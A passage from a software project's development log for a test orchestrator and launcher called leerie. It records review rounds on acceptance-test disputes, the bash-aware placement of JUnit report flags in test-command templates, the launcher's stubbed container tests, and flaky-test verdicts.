  (`test_a_probe_the_template_deselects_is_unrunnable_not_unparseable`).
- **The repair prompt's import line states only what validation saw**: a
  declared import defect whose file loaded on the base and failed an
  assertion is recorded `"assertion"`
  (`test_a_declared_import_defect_that_loaded_is_recorded_as_an_assertion`),
  and the line describes the UNFIXED tree
  (`test_import_cases_are_named_as_import_failures_in_the_repair_section`).
  Report flags are never placed when the runner also appears before a
  separator (`test_report_flags_are_placed_only_where_they_reach_the_runner`).

`tests/test_resolve_skip_acceptance_check.py` pins the flag's resolution order
(CLI → env → leerie.toml → off), mirroring its sibling resolvers.

### A dispute counts only once it is acted on (2026-10-06)

Post-merge review of #282 found a disputing run could still end as no work by
another exit (empty plans, or the satisfied-probe sweep dropping every
subtask), and the next run then accepted "no work" on a dispute nobody acted
on. Seven reversions of the fix, each caught by at least one test below:

- **Protect**
  (`tests/test_filter_satisfied_subtasks.py::test_protected_subtask_is_never_probed_or_dropped`):
  a protected subtask is never handed to the probe, even when the probe would
  call everything satisfied, and the plan is not emptied.
- **When to protect** (`test_pre_sweep_protect`, six cases;
  `test_pre_sweep_protect_errors_protect_nothing`,
  `test_pre_sweep_protect_skipped_with_the_sweep`): a measured failing
  majority protects, a tie included; passing, no sets, nothing measured, no
  fix subtasks and `skip_satisfied_check` (both of which also skip running
  the sets) and any error protect nothing.
- **The reviewer's scenario end to end**
  (`test_dispute_then_probe_drops_everything_keeps_the_fix`): a dispute, then a
  sweep whose probe says "satisfied" to everything, keeps the fix subtask and
  fires neither the sweep's nor A4's no-work exit.
- **Unacted** (`test_mark_dispute_unacted`, three cases;
  `test_an_unacted_dispute_does_not_count`): this run's own dispute is marked
  and persisted, a carried-forward acceptance is not, and the lookup ignores an
  unacted dispute.
- **Wiring** (`test_run_phases_wiring`,
  `test_both_other_no_work_exits_mark_the_dispute_unacted`): source-order
  pins that the protect set is computed before the sweep and passed to it,
  and that each of the two other no-work exits marks the dispute first. The
  behaviour of each helper is pinned by the tests above.

#### Review round 1 fixes (2026-10-06)

The first review of #283 found that an unacted dispute was re-raised on every
run when the held-out tests themselves are wrong: the planners, shown the
failing cases, correctly return nothing, the dispute goes unacted, and the
next run disputes again — the loop the at-most-once rule exists to prevent. A
re-dispute raised past an unacted one is now marked `redispute`, and counts
even if it too goes unacted
(`test_a_wrong_dispute_that_goes_unacted_is_bounded`, three runs' state;
`test_a_first_dispute_is_not_a_redispute`). The tie case and the skip flag
gained the cases named above. Five reversions (the `redispute` write, counting
it, the skip flag, a strict-majority rule in place of
`_acceptance_majority_fails`, and counting unacted disputes) are each caught
by at least one test.

#### The open #282 LOWs (2026-10-06)

- **Held-back names stay held back at the settle**
  (`test_dispute_evidence_names_only_shown_sets`, two cases;
  `test_dispute_with_only_hidden_failures_gives_counts_alone`): the dispute
  evidence reaches the planners, so it names only `_acceptance_shown_indices`
  sets, and gives counts alone when only held-back sets fail
  (`test_shown_indices_hold_back_the_two_highest_from_four` pins the split).
- **No empty promise to the repair**
  (`test_a_section_with_only_hidden_failures_promises_no_names`): when only
  held-back sets fail, the section says every failing test is unseen
  rather than "the failing cases are named below".
- **A template naming its own JUnit path**
  (`test_a_command_naming_its_own_junit_path_gets_ours_appended`, three
  cases; `test_an_appended_junit_path_is_the_report_pytest_writes`, which
  runs pytest and reads the report back): the command's own `--junitxml`
  beat the `PYTEST_ADDOPTS` request, so validation silently had no report;
  ours is now appended after it where it reaches the runner.
- **A first run skips the foregone pre-sweep evaluation**
  (`test_pre_sweep_protect_on_the_validity_base_skips_the_run`, two cases).

Seven reversions, each caught by at least one test: the shown filter on the
dispute names, the counts-only evidence, the hidden-only section header, the
validity-base shortcut, detecting the command's own JUnit option, the
held-back split itself, and the placement check on the appended option.

#### Follow-up: the final #283 review's LOWs (2026-10-06)

- **An appended option past `--` or `)`**
  (`test_a_command_naming_its_own_junit_path_gets_ours_appended`, now six
  cases; `test_report_flags_are_placed_only_where_they_reach_the_runner`, now
  ten — each with a wrapper form whose `--` precedes the runner proper, which
  must still place): #283 appended `--junitxml=<path>` after a template's own,
  which after `--` is a file argument and after `)` a syntax error — a working
  template became a discarded set. `_flags_reach_runner` now refuses both,
  which means no report, as before #283.
- **A failing shown set that named no cases**
  (`test_a_shown_set_naming_no_cases_is_not_called_hidden`,
  `test_unnamed_shown_failures_are_not_called_held_back`): neither the repair
  section nor the dispute evidence calls it held back; and a shown set with no
  verdict is not such a failure
  (`test_an_unmeasured_shown_set_is_not_a_failure_without_names`).
- **The accepted-after-dispute WARNING**
  (`test_accepted_warning_never_ends_in_an_empty_case_list`).
- **No second worktree reset on the first-run shortcut**
  (`test_pre_sweep_protect_on_the_validity_base_skips_the_run` counts
  `_ensure_planning_worktree` calls).

Seven reversions, each caught by at least one test: dropping the `)`/`--`
check, keeping only `)`, keeping only `--`, the unnamed-shown section branch,
the evidence's not-named reason, the WARNING's empty list, and the
re-added worktree reset.

#### Post-merge review of #283 and #284 (2026-10-06)

- **Placement** (`test_report_flags_are_placed_only_where_they_reach_the_runner`
  and `test_a_command_naming_its_own_junit_path_gets_ours_appended` gained
  `$(…)`, grouped-operator and container cases;
  `test_a_file_named_like_the_runner_is_never_the_runner`, two cases;
  `test_a_containerised_pytest_gets_no_environment_request_either`;
  `test_a_file_named_like_a_runner_does_not_borrow_its_exit_codes`): a
  `$(…)` among the runner's arguments no longer stops placement (#284 had
  made `--maxWorkers=$(nproc)` lose jest's report); a `)` stops it only when
  it closes a subshell the runner runs in; operator characters `shlex`
  groups (`))`, `)&&`) are read one at a time; the rendered file is never a
  runner token; and a runner started through a container CLI gets no
  report request (an appended path it cannot create failed a passing run).
- **Mixed named and unnamed failures**
  (`test_mixed_named_and_unnamed_failures_say_the_list_is_partial`,
  `test_dispute_evidence_says_when_names_are_partial`).
- **The planner's reading of acceptance evidence**
  (`test_the_planner_prompt_names_the_evidence_prefix_the_settle_writes`):
  `prompts/planner.md` tells planners how to read counts-only evidence by
  its opening words; the test pins that the settle still writes them.
- **One evaluation per commit**
  (`test_head_results_are_measured_once_per_commit`): the settle, the
  pre-sweep check and the already-fixed check share one measurement; one that
  measured nothing is not kept.

Ten reversions, each caught by at least one test: the file exclusion in
placement and in runner detection, the paren depth, the character-wise
operator scan, the `--` stop, the container check, the mixed-name note in
the section and in the evidence, the cache read, and the rule never to
cache a measurement that measured nothing.

##### Review round 1 of the post-merge fixes (2026-10-06)

- **Container check scoped to the runner's own command**
  (`test_report_flags_are_placed_only_where_they_reach_the_runner` gained
  `docker compose up -d db && npx jest …` and `--rootDir docker`, both
  placed; `test_a_containerised_pytest_gets_no_environment_request_either`
  now also asserts a host pytest after `docker compose up` keeps its
  environment request). The first version matched `docker` anywhere and
  cost a common start-the-database template its report.
- **Files compared normalised**
  (`test_a_file_named_like_the_runner_is_never_the_runner` gained
  `./t/jest`).
- **Operator characters read one at a time, really**: a `))` closing a
  `$(…)` and the runner's subshell at once (the earlier grouped cases sat at
  depth 0, where a whole-token reading also refused, so that reversion
  passed).
- **The mixed-name note follows every name**, the import list included
  (`test_mixed_named_and_unnamed_failures_say_the_list_is_partial`).
- **The accept message names the bound, not "one dispute"**
  (`test_a_second_failing_run_accepts_no_work`).
- **A fresh `_HEAD_ACCEPTANCE_RESULTS` per test** (`tests/conftest.py`'s
  autouse `_fresh_head_acceptance_results`): the `leerie` module is
  session-scoped.

Five reversions, each caught: the container check over the whole command,
raw-token file comparison, a whole-token operator reading, the note before
the import list, and the old accept message.

##### Review round 2 of the post-merge fixes (2026-10-06)

- **The container check per runner occurrence, from the separator before
  it** (`test_only_a_container_that_starts_the_runner_withholds_the_report`,
  seven cases): round 1 sliced from the command's LAST separator, so a
  runner in a container followed by `&& docker compose down`, `| tee` or
  `|| true` was missed; a later containerised occurrence after a host
  `pytest --version` was missed; `docker-compose` (v1) was unknown; and a
  `$(docker port db)` computing a value counted as starting the runner.
  The `)&&` case pins that grouped operator tokens still separate.
- **A newline ends a command** (`test_a_newline_ends_the_runner_command`);
  a trailing one is stripped.
- **Runner detection reads operators as placement does**
  (`test_runner_detection_reads_operators_as_the_shell_does`, three cases):
  `(pytest x)` and `cd w&&pytest x` used to find no runner.

Eight reversions, each caught: slicing from the last separator, checking
only the first occurrence, counting a container inside `$(…)`, dropping
`docker-compose`, lexing newlines as whitespace, not stripping the trailing
newline, plain `shlex.split` for runner detection, and not reading grouped
separators.

##### Review round 3 of the post-merge fixes (2026-10-06)

- **The command is read as bash reads it** (`_shell_unfold`, replaced in round
  6 by `_shell_scan`):
  `test_continuations_and_comments_are_read_as_bash_reads_them` (four cases)
  and the container cases for multi-line `docker run \`/`docker compose run \`
  templates pin that a backslash-newline joins lines (shlex had made it a
  newline token, which round 2 then read as a separator), a trailing comment
  does not swallow appended flags, and a comment does not swallow the newline
  after it. `test_unfolding_does_not_change_what_bash_runs` (replaced in round
  6) (seven cases) runs each raw and unfolded command through real bash.
- **A `#` inside a word is not a comment** (the `uvx --from …#subdirectory`
  case in `test_runner_detection_reads_operators_as_the_shell_does`, whose
  three other cases now each fail under plain `shlex.split`), and a runner
  named only in a comment is not detected
  (`test_a_file_named_like_a_runner_does_not_borrow_its_exit_codes`).
- **A separator inside a `$(…)`** ends the substitution's command only, both
  for a container CLI inside it and one before it.

Seven reversions, each caught: tokenising the raw command, keeping
continuations, a comment at any `#`, shlex's default commenters, separators
inside `$(…)` ending the runner's command, appending to the raw command,
and ignoring single quotes.

##### Review round 4 of the post-merge fixes (2026-10-06)

- **What runs is the template as written, flags appended**
  (`test_continuations_and_comments_are_read_as_bash_reads_them`, now
  seven cases, asserts the exact command): round 3 ran the unfolded
  rewrite, so any reading that differed from bash — a heredoc body's `#`
  lines, a backslash-newline in a quoted heredoc — changed what ran.
  Placement now also needs the appended word to lex as the last word of
  the same command, and never enters a command with a heredoc.
- **`_shell_unfold` closer to bash**
  (`test_unfolding_does_not_change_what_bash_runs` (replaced in round 6), now
  fourteen cases): a `#` after a substitution's `)` is mid-word and after a
  subshell's starts a comment; `$'…'` takes backslash escapes; a CR is a word
  character; `${x#y}`, `$#` and `$((16#ff))` are untouched.
- **Backtick substitutions in the container check**
  (`test_only_a_container_that_starts_the_runner_withholds_the_report`,
  now thirteen cases).

Seven reversions, each caught: running the unfolded form, dropping the
appended-word check, dropping the heredoc check, a substitution's `)`
read as an operator, a CR read as whitespace, no `$'…'` quoting, and no
backtick tracking.

##### Review round 5 of the post-merge fixes (2026-10-06)

- **Placement refuses what the token scan cannot see into**
  (`test_continuations_and_comments_are_read_as_bash_reads_them`, now
  thirteen cases): a backtick after the runner, a quoted `$(…)` hiding that
  the runner runs inside it, a runner handed to `sh -c` as text, and a
  heredoc `<<` grouped with another operator (`(cat)<<EOF`). A trailing
  line continuation is dropped rather than refused.
- **The flags arrive as the runner's last arguments**
  (`test_placed_flags_arrive_as_the_runners_last_arguments`, seven cases):
  each placed command runs through real bash with `jest` defined to print
  its arguments. Two cases have an earlier occurrence of the runner inside a
  `$(…)` or backticks, which must not stop placement.
- **A CR stays in its word**
  (`test_a_carriage_return_is_part_of_a_word_as_in_bash`), and `_shell_unfold`
  handles `${…}` and `<(…)` (`test_unfolding_does_not_change_what_bash_runs`
  (replaced in round 6), now sixteen cases).

Nine reversions, each caught: dropping the backtick-after check, widening
it to any backtick, splitting words on CR, dropping the quoted-`$(…)` check,
dropping the `-c` check, matching only a bare `<<`, keeping a trailing
continuation, ignoring `${…}`, and treating `<(` as a subshell.

##### Review round 6 of the post-merge fixes (2026-10-06)

Round 6 found that the rules layered on `shlex` could not be made right:
`shlex` drops the quotes that tell a quoted `"("` from a subshell's paren,
so `(npx jest -t "(" x)` and `X=$(npx jest -t "(" x)` placed flags where
they broke the command or reached `echo`. `_shell_scan` replaces `shlex`,
`_shell_unfold` and the rules over them: it splits a command into words and
operators as bash does, keeping quoting in mind and recording how deep in
command substitutions each token sits, and the placement rules become plain
statements over those tokens.

- **Scanner against bash** (`test_scanned_words_are_the_words_bash_passes`,
  twelve cases, exact argv; `test_expanding_words_split_where_bash_splits_them`,
  nine cases, word boundaries; `test_expansions_keep_their_words_whole`, two
  cases; `test_a_subshell_paren_is_an_operator_and_a_comment_may_follow`;
  `test_a_carriage_return_is_part_of_a_word_as_in_bash`).
- **Placement** (`test_continuations_and_comments_are_read_as_bash_reads_them`,
  `test_placed_flags_arrive_as_the_runners_last_arguments` and the
  container and detection tests, unchanged in intent): a quoted paren, a
  runner inside a substitution and `sh -xc jest` are refused; a backtick
  among the runner's arguments (`--maxWorkers=`nproc``) and a quoted
  substitution there (`-t "$(echo "a b")"`) place again. (Round 7 found
  no test held `sh -xc jest` or the two placements; they are pinned from
  round 7 on.)
- **Fuzzing, not committed as tests:** 40,000 random inputs scanned with no
  exception or hang; and of 20,000 random valid templates with the runner
  in command position, all 4,739 that were placed delivered the flags as
  the runner's last two arguments under real bash.

Fourteen reversions, each caught: placing at any depth, refusing only
separators, dropping the `--` check, dropping the shell check, no comments,
no continuations, no backtick frames, ignoring heredocs, dropping the probe
check, container CLIs at any depth, no `${…}` frames, unquoted handling
inside double quotes, no `$'…'`, and no `<(…)` frames.

##### Review round 7 of the post-merge fixes (2026-10-06)

- **Escaped quotes and braces inside `${…}`**: in
  `T=a; npx jest ${T//\'/} && cd …` the scan opened a quote at `\'`, so
  flags went to `cd`. A case in
  `test_continuations_and_comments_are_read_as_bash_reads_them` pins it.
  That test also gained a `|<<` heredoc run, `eval jest \;` (new this
  round), and the shapes round 6 claimed but did not test: `sh -xc jest`,
  `--maxWorkers=`nproc`` and `-t "$(echo "a b")"`.
- **`eval`** joins `_SHELLS`: it re-parses appended flags as a command.
- **Runner detection survives a scan that cannot close**
  (`test_runner_detection_reads_operators_as_the_shell_does` gained an
  unparenthesised `case` inside `$(…)`): exit codes still apply.
- **A trailing CR stays in the command that runs**
  (`test_a_trailing_carriage_return_stays_in_the_command_that_runs`).

Seven reversions, each caught: no `${…}` escapes, no `eval`, no fallback
detection, stripping a trailing CR, the old exact `-c` check, a backtick
after the runner refusing placement, and matching only a bare `<<`.

##### Review round 8 of the post-merge fixes (2026-10-06)

- **A redirect ends no command** (`_is_control_op`): `docker compose run
  web 2>&1 npx jest …` had `2>&1` taken for the end of the container's
  command, so the containerised jest got the flags; `sh 2>/dev/null -c
  jest` and `eval >o jest x` hid the shell and `eval` the same way. Cases
  in `test_only_a_container_that_starts_the_runner_withholds_the_report`
  and `test_continuations_and_comments_are_read_as_bash_reads_them` pin
  both, with a redirect in an earlier command still placing.
- **`source` and `.`** join `_SHELLS`; a shell anywhere before the runner
  in its command is refused (`timeout 60 sh -c jest`).
- **The scan against bash, for what round 7 changed and more**
  (`test_expanding_words_split_where_bash_splits_them` gained escaped
  `}`, `'` and `"` inside `${…}` and a comment inside backticks, which
  ends at the backtick; `test_scanned_words_are_the_words_bash_passes`
  gained `$"…"` and a lone trailing backslash, which bash keeps).
- **The detection fallback drops comments**
  (`test_runner_detection_reads_operators_as_the_shell_does`: a runner
  named only in a comment after an unclosable `case` is not detected).

Six reversions, each caught: a redirect ending the command, no `source`
or `.`, a fallback that keeps comments, `$"…"` keeping its `$`, a
backtick comment running to the newline, and no `${…}` escapes.


#### Edge cases in reading test commands, after 0.37.0 (2026-10-06)

The ninth review of #285's last commit (which merged as 97aa2b2 and
shipped in 0.37.0) and fuzzing against real bash left these, fixed here:

- **`>|` is a redirect** (`_split_shell_ops`): a `|` test per character
  read it as a pipe, so `docker run img >|out npx jest …` and
  `sh >|o -c jest` hid the container CLI and the shell. Operator runs now
  split into bash's operators longest first. Cases in
  `test_only_a_container_that_starts_the_runner_withholds_the_report` and
  `test_continuations_and_comments_are_read_as_bash_reads_them`, with
  `ls ;>o npx jest …` still placing.
- **`eval`, `source` and `.` only as the command word**
  (`_takes_runner_as_text`): a bare `.` argument (`npx --prefix . jest`)
  no longer refuses placement; `FOO=1 . run.sh jest` still does.
- **Backtick bodies read as bash reads them**: the body up to the closing
  backtick, its backslash before `$`, `` ` ``, `\` (and `"` in double
  quotes) removed, scanned as a command of its own. `` `echo a\\";` `` was
  the one command of 6,104 valid fuzzed ones the scan rejected; after the
  change none of 14,315 (three seeds) is. A case in
  `test_expanding_words_split_where_bash_splits_them` pins it.
- **`$'…'` decodes like bash** (`_ansi_c_escape`; seven cases in
  `test_scanned_words_are_the_words_bash_passes`).
- **The detection fallback keeps a mid-word `#`**
  (`test_runner_detection_reads_operators_as_the_shell_does`).
- **Word boundaries from syntax alone**: `_bash_argv` sets `IFS=` and
  `set -f`, so bash no longer splits an unquoted expansion's result — which
  the scan cannot know — and the escaped-`}` case now fails without the
  `${…}` escape fix (`"${U:-x\} y} c"`).

Seven reversions, each caught: no backslash removal in backtick bodies,
the old per-character control test, builtins anywhere, a fallback with
`shlex`'s comments, keeping `$'…'` escapes verbatim, no `${…}` escapes,
and a heredoc only as a bare `<<`.

##### Review round 1 of the edge-case fixes (2026-10-07)

- **The command word is found as bash finds it** (`_command_word`): the
  first version took a redirect's target (`>o eval jest \;`), an fd number
  (`2>/dev/null eval …`) or a prefix (`!`, `time -p`, `command`,
  `builtin`) for the command, so `eval`, `source` and `.` hid behind them
  again — 140 of 2,934 fuzzed placements sent flags to `eval` or a sourced
  script. `_ASSIGNMENT_RE` now also matches `NAME+=` and `NAME[i]=`. Nine
  cases in `test_continuations_and_comments_are_read_as_bash_reads_them`.
- **`\c` spans what bash spans** (`$'\c'`, `$'\c\\'`, `$'\c\''`,
  `$'\c?'` in `test_scanned_words_are_the_words_bash_passes`), and `\U`
  beyond Unicode no longer raises
  (`test_expanding_words_split_where_bash_splits_them`, which also gained
  `$${`, read as the PID parameter).
- **A quoted `'#x'` is not a comment in the detection fallback**
  (`test_runner_detection_reads_operators_as_the_shell_does`).

Eleven reversions, each caught: no redirect-target skip, no fd skip, no
prefixes, no `time -p`, the old assignment pattern, `$'\c'` consuming the
quote, no `\c\` case, `\c?` as 0x1f, `chr` beyond Unicode, `$$` as `$`
then `${`, and a fallback that drops quotes.

Fuzz, not committed: 15,000 templates with shells, `eval`, `source`, `.`,
containers and wrappers behind random redirects, assignments and
prefixes; of the 5,880 placed, none put the flags into `eval`, a sourced
script, a shell or a container stub under real bash.

##### Review round 2 of the edge-case fixes (2026-10-07)

- **Four shapes the command-word finder still missed** — a separator and
  a redirect fused in one operator run (`true;>o eval jest \;`, where the
  command now starts at the run, `_ends_in_redirect`), a `{fd}>x`
  redirect (`_FD_WORD_RE`), prefix options (`command -p`, `time -p --`,
  `builtin --`) and `coproc`. Seven cases in
  `test_continuations_and_comments_are_read_as_bash_reads_them`, one of
  them a fused run that still places.
- **The detection fallback** (`_first_comment`, replaced in round 3 by
  `_strip_comments`) cuts at the first comment
  found by a quote-aware pass, then splits POSIX-style: round 1's
  `posix=False` split a quoted word at its spaces (`-run='Foo pytest'`
  named pytest) and read a quoted `#` as a comment. Two cases in
  `test_runner_detection_reads_operators_as_the_shell_does`.

Six reversions, each caught: no fused-run start, no `{fd}`, no prefix
options, no `coproc`, the `posix=False` fallback, and a comment finder
blind to quotes.

##### Review round 3 of the edge-case fixes (2026-10-07)

- **A comment ends at its newline in the detection fallback too**
  (`_strip_comments`, which replaces round 2's `_first_comment`): round 1
  and 2 cut the command from the first comment to its end, so a runner on
  a later line was lost. The pass also tracks `$'…'`, `${…}`, backticks
  and substitution parens, so `$(echo u)#sub` and `${A:-a #b}` hide
  nothing; `_rough_words` replaces `shlex.split` there, which fails on
  `$'…'`. Six cases in
  `test_runner_detection_reads_operators_as_the_shell_does`.
- **A command word an expansion builds** (`$E jest`, `$(echo eval) jest`)
  is treated as a builtin that takes the runner as text: it may be one.
- **More shells and container CLIs**: `ash`, `mksh`, `yash`, `fish`,
  `csh`, `tcsh`; `finch`, `ctr`, `buildah`, `apptainer`, `singularity`.
  Four cases across the placement and container tests (the two
  expansion-word cases above make six).

Eight reversions, each caught: a comment to the end of the command, a
substitution's `)` as an operator, `${…}` ignored, `$'…'` ignored,
expansion command words allowed, the old shell list, the old container
list, and `shlex.split` in the fallback. Two more pieces of the first
draft (a second `${…}` check and a backtick boundary) survived their
reversions as redundant and were dropped.

##### Review round 4 of the edge-case fixes (2026-10-07)

- **A backtick in a comment is part of the comment**: `_strip_comments`
  now knows whether it is inside a backtick body, and only there does a
  backtick end a comment. Round 3's version stopped at any backtick, so
  `# see `foo`, don't` opened a quote that hid the next line's runner
  (a regression against main). It also reads `$$` as the PID and keeps
  the word boundary across a line continuation; `_rough_words` reads `$$`
  too. Five cases in `test_runner_detection_reads_operators_as_the_shell_does`.
- **The expansion rule narrowed** (`_may_expand_to_builtin`): a `/` outside
  `${…}`, `$(…)` and backticks means no builtin lookup, so
  `$VENV/bin/python -m pytest --junitxml=…` places again; `$NPX jest` and
  `$PYTHON -m pytest --junitxml=…` are still refused, at their report's
  cost (cases in `test_a_command_naming_its_own_junit_path_gets_ours_appended`
  and `test_continuations_and_comments_are_read_as_bash_reads_them`).
- **Brace expansion** (`{eval,} jest`, `{sh,} -c jest`,
  `{docker,} run img pytest …`) withholds the report in the container
  check; more shells (`rbash`) and container or remote CLIs (`oc`,
  `lima`, `colima`, `podman-remote`, `nerdctl.lima`, `lxc`, `distrobox`,
  `toolbox`, `flatpak`, `ssh`, `fly`, `gcloud`, `su`).

Eight reversions, each caught: a backtick ending any comment, no `$$` in
the stripper, a continuation clearing the boundary, no `$$` in
`_rough_words`, no `/` narrowing, no brace check, no `ssh`, and no
`lima`. A first-draft brace check in `_takes_runner_as_text`
survived its reversion — the container check already withholds the whole
report — and was dropped.

##### Review round 5 of the edge-case fixes (2026-10-07)

No HIGH or MEDIUM. Fixed:

- **A JSON value in an assignment is not a brace expansion**
  (`TS_NODE_COMPILER_OPTIONS='{"module":…,"strict":true}' npx jest`):
  bash brace-expands no `NAME=` word, so the container check skips them.
- **`$${` and `\${` open no `${…}`** in the fallback's comment pass.
- **A `/` inside a nested expansion** (`${E:-${F}/}`) is no longer taken
  for a literal one (`_outside_expansions`).
- **Commands that run as another user** (`sudo`, `runuser`, `doas`) and
  `incus`, `devcontainer`, `podman-compose`, `multipass` withhold the
  report, as `su` already did.

Five reversions, each caught. Disclosed rather than fixed, both contrived:
an unquoted expansion whose value holds a space can split a command word
(`E='eval '; $E/x jest`), and a heredoc body with an odd number of
backticks can mislead the fallback's backtick tracking. A package or
folder named like a listed CLI before the runner (`yarn workspace
toolbox jest`) loses its report.

## Launcher `--help` host fast path

`tests/test_launcher_help_fast_path.py` runs the real launcher with
`nerdctl`/`docker`/`colima`/`flyctl`/`aws` stubs that record and fail any call.
`--help`/`-h` (including with `--runtime fly|ec2`) must exit 0, print exactly
the orchestrator's own `--help` text (so a new flag needs no extra step), call
no stub, print no `finalize` line, and write nothing under `$HOME`; a `--help`
after `--` is not help (and exits non-zero), `prune --help` keeps its own
usage, and a PATH with no `python3` yields one error line and exit 1 rather
than a fall-through to the run path. Six of the eight tests fail against the
pre-change launcher.

## Launcher end to end against a stub `nerdctl`: keepalive, signals, `--`, top level

`tests/launcher_stub_run.py` runs the real launcher with a stub `nerdctl`
(shell builtins and absolute paths only) whose `run` records its argv and
"runs the container" as a `sleep` that `kill` ends. Every process a launch
starts carries a unique `LEERIE_TEST_MARK`, and each test kills whatever
still carries it in `finally`. The world, not the host, decides the
launcher's AppArmor gate: a stub `cat` answers the three files the probes
read (the LSM list, the loaded profiles' names, the installed profile; their
paths read from `scripts/runtime-install.sh`) from the world, and passes
every other `cat` to the real one. `make_world(apparmor=)` is `current`
(the default), `none` or `stale`.

- `tests/test_launcher_stage_keepalive.py` (review round 26 M1): with stdout
  on a pipe, the reader gets EOF within 15 s of the launcher's exit and no
  marked process is left. The keepalive as shipped, sent TERM, takes its
  `sleep` with it.
- `tests/test_launcher_signal_stops_run.py` (review round 27 O1): TERM and
  INT to the launcher during a 300 s container exit 143 / 130 within 20 s,
  after `nerdctl kill`, with the client gone and the cidfile removed. A
  TERM in the created window (the cidfile written, the task not started)
  ends the launcher with 143 within 5 s, and the container never starts.
- `tests/test_launcher_removes_its_container.py` (2026-11-05: seven
  Ctrl-C'd launches left four `Created` containers pinning about 15 GB of
  older versions' images): the stub's container store, whose `--rm` is the
  client's. INT, TERM and HUP during a run leave no container and no marked
  process; a run that ends leaves none, with the client's `--rm` or without
  it; the EXIT trap removes after the kill and before the cidfile goes, by
  the cidfile's ID or else the name; the skip line still names the run the
  run-id file named. The next launch removes, before its run, only
  leerie-named, matching-labelled, `Created`/`Exited` containers whose
  launcher is dead, with `rm` never forced, and the image such a container
  held goes in the same launch.
- `tests/test_launcher_double_dash.py` (review round 27 O3): `--no-push --
  <task>` for `-task`, `--no-push` and `--state-dir` hands the container
  every flag before `--` and `-- <task>` last. `-- --no-push` is a task, not
  a push opt-out. A source rule requires every top-level `for arg in "$@"`
  scan to handle `--`.
- `tests/test_launcher_repo_top_level.py` (review round 27 O4): from
  `<repo>/sub`, `/work` is the top level, `USER_REPO` its name, and the
  default state dir is keyed and owned by it. A relative task file and
  `--answers` under `sub/` reach the container as `sub/...`, and a task file
  only at the top level is not found from `sub/`. At the top level nothing
  is rewritten.

Twelve of these fourteen tests fail against the previous launcher, each on
its own defect (output is written to a file, not a pipe, so the keepalive's
orphan cannot time out the others). The two that pass on both are controls:
the missing task file from `sub/`, and nothing rewritten at the top level.

`tests/test_launcher_stub_run_apparmor.py` (4 tests) drives each world state
through the real launcher and its real probes: `current` hands `nerdctl run`
`seccomp=unconfined` and `apparmor=leerie-container`, `none` only the
first, `stale` stops with "not loaded (or is stale)" before `nerdctl run`,
and an unknown state is refused. Before the stub, every test running the
launcher through this harness read the host's securityfs and
`/etc/apparmor.d/`, and passed only where the loaded profile was this
checkout's. Measured 2026-11-03 on a host whose loaded profile was older:
13 of the harness's 16 tests (the four files above and the relay test in
`tests/test_terminal_text.py`) failed, every one that reaches the gate.
With the stub's call removed, 3 of the 4 fail on that host (`current`,
`none`, the refusal); the states disagree, so on any host at least two
fail.

## Launcher `list` / `--report` host path and bash 3.2 parse

`tests/test_launcher_readonly_host_path.py` runs the real launcher against a
tmp `$HOME` holding one finished run, with failing `nerdctl`/`docker`/`colima`/
`flyctl`/`aws` stubs on PATH. `list` (with `--status`, `--runtime`), and
`--report` (bare, with an id, `--report=ID`, with `--run-id`) must exit 0,
print byte-for-byte what the orchestrator prints for the same state root, call
no stub and print no `finalize` line. `--state-dir` (launcher-only) must be
honored and not leaked to argparse. Two fallback tests pin that the allowlist
is closed: an unlisted flag, or no `python3`, keeps the container path. Ten of
the twelve tests fail against the previous launcher; the two fallback tests
pass on both.

`tests/test_launcher_bash32_parse.py` has a static scan that runs on every
platform (no apostrophe in a heredoc body nested in `$(`, with an anti-vacuity
floor on how many such heredocs it finds) and `/bin/bash -n leerie`, which runs
only where `/bin/bash` is 3.2 and skips on CI. Two of its three tests fail
against the previous launcher on a Mac; only the static scan is visible to CI.

## B\* verdicts, the shared re-drive budget and the run outcome

`tests/test_bstar_confirm.py` covers B\* (DESIGN §9 *Which failures are
new*): the host PSI reader and gate (the gate is pinned to
`/proc/pressure/cpu`, paired with a test that the default reader is the one
called), the per-ID verdict (interleaved base-first pairs, a flake or a
base failing on some reruns is `resource_affected`, a base failing every
rerun is `pre_existing`, a gate timeout or an unreadable PSI file
escalates to 5 pairs, the budget cuts pairs short), the report parser,
and end-to-end runs against a real pytest suite in a real git repo (the
`e3_repo` fixture) — among them one real regression confirmed new while an
alternating flake is typed `resource_affected`. One of them executes
`_run_final_conformance` (`test_final_loop_continues_only_on_a_confirmed_new_failure`): with
the `tests` axis red on every round, the loop stops after one round when no
ID is confirmed new, and spends every round when one is.

Review round 6 H1 (a budget shortfall is unsettled, not `new`): the same
file pins that a candidate with no finished base/final pair is
`budget_short_unsettled` (`test_a_rerun_ending_past_the_budget_with_no_verdict_is_not_a_run`,
rewritten from the zero-rerun `new` it used to pin), that a discovery find
is never new on a shortfall, that `confirm_budget_sec = 0` runs no gate and
no rerun, `_confirm_select`'s ranking and sizing, both empty-base-list
callers of the final diff (a scoped command, unknown baseline IDs — review
round 6 D-H3), a file sized out of the final diff, and the as-written retry
bounded by what is left (review round 6 C1).

#577 (a serial form never contradicts the command's own flags; DESIGN §9
step 2): `test_the_serial_rerun_never_contradicts_the_commands_flags` drives
the real `_capture_failing_test_ids(serial=True)` (only `_run_streaming`
stubbed) on commands passing xdist `-n auto`, `-n4`, `--numprocesses=2`,
`--dist load` and `--maxprocesses=2`. Each one's serial attempt ends `-n 0`,
never `-p no:xdist`, which would make the option an unknown argument and
drop the confirm to its parallel form, and a command passing none keeps
`-p no:xdist`. `test_only_the_runners_own_words_call_for_the_override`
pins that an operand after `--`, another command's `-n` and one inside a
substitution leave the plain flags.

#532 (a failure the budget left unsettled on the tree that ships is never
`done`, base side or not; DESIGN §9 step 4):
`tests/test_budget_unsettled_is_never_done.py` drives the real measurement,
`_confirm_final_test_failures` / `_run_ci_parity_final` →
`_unmeasured_on_shipping_tree` → `_decide_outcome` on real git and pytest:
- a real break slower than the budget, with the base IDs known and with a
  scoped command, ends `unconverged` with its typed reason (main: `done`);
- with a budget that fits, the same break is `new`; failures the base shares
  still end `done`;
- CI parity's final confirm leaving a red check unsettled ends `unconverged`;
- a CI record of another tree is not the shipping tree's.

`tests/test_base_form_unsettled_is_never_done.py` does the same for a
base-form case (`existing_behaviour.unsettled`) through the real
`_check_existing_behaviour`. Mutation: restoring the base-unknown gate fails
the two crowded-break tests; dropping the CI line fails the CI test; dropping
the CI line's other-tree guard fails the other-tree test; dropping the
base-form line fails the base-form test.
The same file pins the edge: a case a required item's probe contradicts
(task-required) is the task's change whichever way B\* settles it, so it is
moved out of `unsettled` into `task_required` by
